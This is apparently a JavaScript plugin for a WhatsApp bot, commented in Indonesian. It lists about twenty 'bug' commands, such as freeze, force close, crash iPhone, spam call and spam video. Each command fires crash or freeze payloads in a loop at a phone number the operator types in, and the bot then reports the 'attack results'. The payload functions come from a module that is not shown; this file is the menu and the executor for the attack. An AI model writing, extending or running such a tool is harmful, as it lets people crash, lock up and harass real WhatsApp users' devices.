// cr: ported from SC_BUG_WA_VIA_TELE_V2 → haimiya md format
"use strict";
const path = require("path");

const {
  sleep,
  Delay, blankPACKING, BlankChatnoctra, XST44, nativeFrz, RaP,
  CrashLockScreen, kontolbapalu, LocatonStc, FreezeHard, locxX,
  GlxButton, crashuix, BlankFreeze, iosQsx, ExIOS, PahinaApple,
  IphoneCrash, freezeios, iosCtt, blankIosNewest, StuckLogo,
  Delayultimate, BulldozerQuota, BulldozerQuotaV2, BulldozerQuotaV3,
  convQtd, delayerhard, xofm, unknowbuts, fcmessages, xlocCLog,
  xxx, UIHard, bawsflow,
  ObsidiaCrash, ObsidiaCrashV2, spamVideo, ForceNoClick,
  LockChatXDesah,
  LayInvisibleCombo, FrameCombo, FCCombo, BulldozerCombo,
  SpamCallCombo, HardCombo, FreezeCombo, ComboAll, StuckCombo,
  FcIOSCombo, CrashIOSCombo, KillIOSCombo
} = require("./_nomor");

// ── Semua bug nomor yang diport ───────────────────────────────────────────────
const BUG_LIST = [
  { cmd: "layinvisible",  label: "BEBAS SPAM DELAY",       fn: LayInvisibleCombo,              rec: "5-10" },
  { cmd: "frame",         label: "HARD DELAY X FREEZE",    fn: FrameCombo,                     rec: "5-10" },
  { cmd: "fc",            label: "FORCE CLOSE NO CLICK",   fn: FCCombo,                        rec: "5-10" },
  { cmd: "bdelayultimate",label: "DELAY AMAN NOKOS",       fn: Delayultimate,                  rec: "5-10" },
  { cmd: "dozer",         label: "X-BULLDOZER",            fn: BulldozerCombo,                 rec: "3-5"  },
  { cmd: "bcombo",        label: "X-COMBO",                fn: ComboAll,                       rec: "3-5"  },
  { cmd: "spamcall",      label: "SUPER CRASH UI",         fn: SpamCallCombo,                  rec: "3-5"  },
  { cmd: "bhard",         label: "OVER BLANK & FREEZE",    fn: HardCombo,                      rec: "3-5"  },
  { cmd: "bfreeze",       label: "X-FREEZE HARD",          fn: FreezeCombo,                    rec: "3-5"  },
  { cmd: "bstuck",        label: "FREEZE CLICK STUCK",     fn: StuckCombo,                     rec: "3-5"  },
  { cmd: "fcios",         label: "FORCE CLOSE iOS",        fn: FcIOSCombo,                     rec: "3-5"  },
  { cmd: "crashios",      label: "CRASH IPHONE",           fn: CrashIOSCombo,                  rec: "3-5"  },
  { cmd: "killios",       label: "COMBO ALL CRASH IPHONE", fn: KillIOSCombo,                   rec: "3-5"  },
  { cmd: "lockchatkx",   label: "LOCK CHAT X DESAH 💀",   fn: LockChatXDesah,                 rec: "1-3"  },
  { cmd: "obsidiacrash",  label: "OBSIDIA CRASH",          fn: ObsidiaCrash,                   rec: "3-5"  },
  { cmd: "obsidiav2",     label: "OBSIDIA CRASH V2",       fn: ObsidiaCrashV2,                 rec: "3-5"  },
  { cmd: "bspamvideo",   label: "SPAM VIDEO",              fn: (s, t) => spamVideo(s, t, 50),  rec: "1"    },
  { cmd: "forcenoclick",  label: "FORCE NO CLICK",         fn: ForceNoClick,                   rec: "5-10" },
  { cmd: "bxxx",          label: "FORCLOSE INFINITY",      fn: xxx,                            rec: "1-3"  }
];

// ── Semua perintah yang didukung plugin ini ───────────────────────────────────
const ALL_CMDS = ["bugwa", "listbugwa", ...BUG_LIST.map(b => b.cmd)];

// ── pluginConfig — command utama: bugwa + semua sub-command ──────────────────
const pluginConfig = {
  name       : "bugwa-nomor",
  alias      : [],
  command    : ALL_CMDS,
  category   : "owner",
  description: "Bug WA nomor: delay, freeze, crash, combo, iOS, dll.",
  usage      : ".bugwa <nomor> <loop> <bug>\nContoh: .bugwa 6281234567890 5 frame",
  example    : ".bugwa 6281234567890 3 bfreeze",
  isOwner    : true,
  isPremium  : false,
  isGroup    : false,
  isPrivate  : true,
  cooldown   : 5,
  energi     : 0,
  isEnabled  : true
};

// ── Handler ───────────────────────────────────────────────────────────────────
async function handler(m, { sock }) {
  const cmd  = (m.command || "").toLowerCase();
  const args = (m.args || []);

  // .listbugwa — tampilkan daftar bug
  if (cmd === "listbugwa" || cmd === "bugwa" && !args[0]) {
    const lines = BUG_LIST.map(
      (b, i) => `${i + 1}. \`.${b.cmd}\` — *${b.label}* (rec: ${b.rec}x)`
    ).join("\n");
    return m.reply(
      `╭─「 💥 *LIST BUG WA NOMOR* 」\n` +
      `│\n` +
      `│ Format: \`.${b_cmd()} <nomor> <loop> <detik_jeda>\`\n` +
      `│ Atau gunakan langsung:\n` +
      `│ \`.frame 6281234 5\`\n` +
      `│\n` +
      `${lines}\n` +
      `╰──────────────────\n` +
      `> _Semua bug dijalankan via WA sender aktif_`
    );
  }

  // .bugwa <nomor> <loop> <bug> — shorthand dispatch
  if (cmd === "bugwa") {
    const [nomor, loopRaw, bugCmd] = args;
    if (!nomor || !loopRaw || !bugCmd) {
      return m.reply(
        `❌ Format salah.\n\n` +
        `*Cara pakai:*\n` +
        `\`.bugwa <nomor> <loop> <bug>\`\n` +
        `Contoh: \`.bugwa 6281234567890 5 frame\`\n\n` +
        `Lihat daftar bug: \`.listbugwa\``
      );
    }
    const entry = BUG_LIST.find(b => b.cmd === bugCmd.toLowerCase());
    if (!entry) {
      return m.reply(`❌ Bug *${bugCmd}* tidak ditemukan.\nKetik \`.listbugwa\` untuk daftar bug.`);
    }
    return runBug(m, sock, entry, nomor, parseInt(loopRaw) || 1);
  }

  // direct sub-command: .frame 6281234 5
  const entry = BUG_LIST.find(b => b.cmd === cmd);
  if (!entry) return; // bukan command kita, skip

  const [nomor, loopRaw] = args;
  if (!nomor) {
    return m.reply(
      `❌ Format: \`.${entry.cmd} <nomor> <loop>\`\n` +
      `Contoh: \`.${entry.cmd} 6281234567890 5\`\n\n` +
      `📌 *${entry.label}* — rekomendasi: ${entry.rec}x`
    );
  }

  return runBug(m, sock, entry, nomor, parseInt(loopRaw) || 1);
}

// ── Core executor ─────────────────────────────────────────────────────────────
async function runBug(m, sock, entry, nomor, loop) {
  // normalisasi nomor → JID
  const rawNum = nomor.replace(/\D/g, "");
  const target = rawNum.endsWith("@s.whatsapp.net") ? rawNum : `${rawNum}@s.whatsapp.net`;

  if (!rawNum || rawNum.length < 7) {
    return m.reply(`❌ Nomor tidak valid: *${nomor}*`);
  }

  loop = Math.max(1, Math.min(loop, 50)); // cap 50 loop

  await m.react("⚡");
  await m.reply(
    `💥 *${entry.label}*\n\n` +
    `> Target : \`${rawNum}\`\n` +
    `> Loop   : ${loop}x\n` +
    `> Jenis  : ${entry.cmd}\n\n` +
    `_Memulai serangan..._`
  );

  let ok = 0, fail = 0;
  for (let i = 0; i < loop; i++) {
    try {
      await entry.fn(sock, target);
      ok++;
    } catch (e) {
      fail++;
      console.error(`[bugwa-nomor] ${entry.cmd} loop ${i + 1} error:`, e.message);
    }
    if (i < loop - 1) await sleep(1200);
  }

  await m.react(fail === loop ? "❌" : "✅");
  return m.reply(
    `📊 *HASIL SERANGAN*\n\n` +
    `> Bug    : *${entry.label}*\n` +
    `> Target : \`${rawNum}\`\n` +
    `> Berhasil: ${ok}/${loop}\n` +
    `> Gagal  : ${fail}/${loop}`
  );
}

function b_cmd() { return "bugwa"; }

module.exports = { config: pluginConfig, run: handler };
